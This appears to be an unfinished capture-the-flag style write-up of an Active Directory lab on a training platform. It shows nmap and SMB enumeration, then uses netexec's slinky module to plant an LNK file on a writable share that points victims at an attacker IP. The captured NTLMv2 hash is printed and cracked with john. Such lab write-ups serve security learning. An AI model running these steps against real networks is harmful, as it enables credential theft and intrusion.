# Attacktive Directory
- Platform:  HACKSMARTER
- Link: https://www.hacksmarter.org/courses/f45b3f86-5535-41c1-8f39-eb728b54132f/take/orion
- OS: 
- Tags: AD

Disclaimer: This writeup is for my personal learning record only. Please kindly forgive any mistaken content. If there is any infringement, please contact me immediately and I will remove it.



### Preview
![](assets/Pasted%20image%2020261230115155.png)


DOMAIN=orion.local
IP=10.0.0.5
USER=
PASS=
## Enumeration 

### Nmap for the IT Workstation

```
nmap -p135,139,445,3389 -sCV  -Pn  -sT  $IP -T4 --min-rate 4000
Starting Nmap 7.99 ( https://nmap.org ) at 2026-12-30 13:01 +0800
Nmap scan report for 10.0.0.6
Host is up (0.38s latency).

PORT     STATE SERVICE       VERSION
135/tcp  open  msrpc         Microsoft Windows RPC
139/tcp  open  netbios-ssn   Microsoft Windows netbios-ssn
445/tcp  open  microsoft-ds?
3389/tcp open  ms-wbt-server
|_ssl-date: TLS randomness does not represent time
| rdp-ntlm-info: 
|   Target_Name: ORION
|   NetBIOS_Domain_Name: ORION
|   NetBIOS_Computer_Name: WS-IT
|   DNS_Domain_Name: orion.local
|   DNS_Computer_Name: WS-IT.orion.local
|   DNS_Tree_Name: orion.local
|   Product_Version: 10.0.26100
|_  System_Time: 2026-12-30T05:01:57+00:00
| ssl-cert: Subject: commonName=WS-IT.orion.local
| Not valid before: 2026-10-02T15:45:35
|_Not valid after:  2027-04-03T15:45:35
1 service unrecognized despite returning data. If you know the service/version, please submit the following fingerprint at https://nmap.org/cgi-bin/submit.cgi?new-service :
SF-Port3389-TCP:V=7.99%I=7%D=12/30%Time=6B349035%P=aarch64-unknown-linux-g
SF:nu%r(TerminalServerCookie,13,"\x03\0\0\x13\x0e\xd0\0\0\x124\0\x02\?\x08
SF:\0\x02\0\0\0");
Service Info: OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
|_nbstat: NetBIOS name: WS-IT, NetBIOS user: <unknown>, NetBIOS MAC: 12:ff:c6:c8:ce:01 (unknown)
| smb2-security-mode: 
|   3.1.1: 
|_    Message signing enabled and required
| smb2-time: 
|   date: 2026-12-30T05:01:57
|_  start_date: N/A

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 71.47 seconds


```

### SMBMAP

```
smbmap -H $IP -u 'guest'

    ________  ___      ___  _______   ___      ___       __         _______
   /"       )|"  \    /"  ||   _  "\ |"  \    /"  |     /""\       |   __ "\
  (:   \___/  \   \  //   |(. |_)  :) \   \  //   |    /    \      (. |__) :)
   \___  \    /\  \/.    ||:     \/   /\   \/.    |   /' /\  \     |:  ____/
    __/  \   |: \.        |(|  _  \  |: \.        |  //  __'  \    (|  /
   /" \   :) |.  \    /:  ||: |_)  :)|.  \    /:  | /   /  \   \  /|__/ \
  (_______/  |___|\__/|___|(_______/ |___|\__/|___|(___/    \___)(_______)
-----------------------------------------------------------------------------
SMBMap - Samba Share Enumerator v1.10.7 | Shawn Evans - ShawnDEvans@gmail.com
                     https://github.com/ShawnDEvans/smbmap

[*] Detected 1 hosts serving SMB                                                                                                  
[*] Established 1 SMB connections(s) and 1 authenticated session(s)                                                          
                                                                                                                             
[+] IP: 10.0.0.6:445    Name: 10.0.0.6                  Status: Authenticated
        Disk                                                    Permissions     Comment
        ----                                                    -----------     -------
        ADMIN$                                                  NO ACCESS       Remote Admin
        C$                                                      NO ACCESS       Default share
        Company                                                 NO ACCESS       Company documents - all staff
        x                                                    READ ONLY       Remote IPC
        IT                                                      NO ACCESS       IT admins only
        Uploads                                                 READ, WRITE     Public Upload Share
[*] Closed 1 connections                                                                                  

```

##### Nothing in  IPC$

#### Get some information from the Uploads share file

```
 get README.txt -
Orion Corp - Public Upload Share
=================================

This share is provided for staff to drop files for the IT department
(scanned documents, logs, screenshots, driver files, etc.).

GUIDELINES
----------
- Files placed here are collected and processed by IT daily.
- Do NOT store sensitive or personal data in this folder.
- Files older than 30 days are automatically removed.
- For urgent requests, contact the helpdesk: helpdesk@orion.local

Thank you,
Orion Corp IT Operationsgetting file \README.txt of size 509 as - (0.4 KiloBytes/sec) (average 0.4 KiloBytes/sec)
smb: \> 

```

#### Since it's writable, I am trying to NTML_Theft.py it. I've tried it for a while, but it's doesn't work for me this time. So I try Slinky module. it works.

```
nxc smb $IP -u 'guest' -p '' -M slinky -o SERVER=192.168.211.2 NAME=0xB1rd SHARES=Uploads
/usr/lib/python3/dist-packages/lsassy/impacketfile.py:90: SyntaxWarning: 'return' in a 'finally' block
  return True
SMB         10.0.0.6        445    WS-IT            [*] Windows 11 / Server 2025 Build 26100 x64 (name:WS-IT) (domain:orion.local) (signing:True) (SMBv1:None)                                                                                                                                                          
SMB         10.0.0.6        445    WS-IT            [+] orion.local\guest: 
SMB         10.0.0.6        445    WS-IT            [-] Provided Neo4J credentials (neo4j:bloodhoundcommunityedition) are not valid.
SMB         10.0.0.6        445    WS-IT            [*] Enumerated shares
SMB         10.0.0.6        445    WS-IT            Share           Permissions     Remark
SMB         10.0.0.6        445    WS-IT            -----           -----------     ------
SMB         10.0.0.6        445    WS-IT            ADMIN$                          Remote Admin
SMB         10.0.0.6        445    WS-IT            C$                              Default share
SMB         10.0.0.6        445    WS-IT            Company                         Company documents - all staff
SMB         10.0.0.6        445    WS-IT            IPC$            READ            Remote IPC
SMB         10.0.0.6        445    WS-IT            IT                              IT admins only
SMB         10.0.0.6        445    WS-IT            Uploads         READ,WRITE      Public Upload Share
SLINKY      10.0.0.6        445    WS-IT            [+] Found writable share: Uploads
SLINKY      10.0.0.6        445    WS-IT            [+] Created LNK file on the Uploads share

```

```
ORION\b.williams
[SMB] NTLMv2-SSP Hash     : b.williams::ORION:18a819eb63a1105e:18CAE012F9721C94CDFBDD1663247F32:010100000000000000B269566198DD018D748A5567381A960000000002000800520053004800480001001E00570049004E002D004E00350054003300480044005200320051004700460004003400570049004E002D004E0035005400330048004400520032005100470046002E0052005300480048002E004C004F00430041004C000300140052005300480048002E004C004F00430041004C000500140052005300480048002E004C004F00430041004C000700080000B269566198DD01060004000200000008003000300000000000000000000000002000001C331DA9556B5BBCB2D47AC602BD60EC9EDE25D564F34CEAA55D30DA449EC08D0A001000000000000000000000000000000000000900240063006900660073002F003100390032002E003100360038002E003200310031002E0032000000000000000000 


john hash_ntlm --wordlist=/usr/share/wordlists/rockyou.txt
Using default input encoding: UTF-8
Loaded 1 password hash (netntlmv2, NTLMv2 C/R [MD4 HMAC-MD5 32/64])
Will run 5 OpenMP threads
Press 'q' or Ctrl-C to abort, almost any other key for status
williams123      (b.williams)     
1g 0:00:00:00 DONE (2026-12-30 13:29) 11.11g/s 3640Kp/s 3640Kc/s 3640KC/s 24782478..01diva
Use the "--show --format=netntlmv2" options to display all of the cracked passwords reliably
Session completed. 

```


DOMAIN=orion.local
IP=10.0.0.5
USER=b.williams
PASS=williams123

#### BloodHound and search for As-rep and Kerbroasting

```

```

## Initial Access 

## Post Exploitation 
## Privilege Escalation 

## Flags  

**Try youself**
## Takeaway 


## References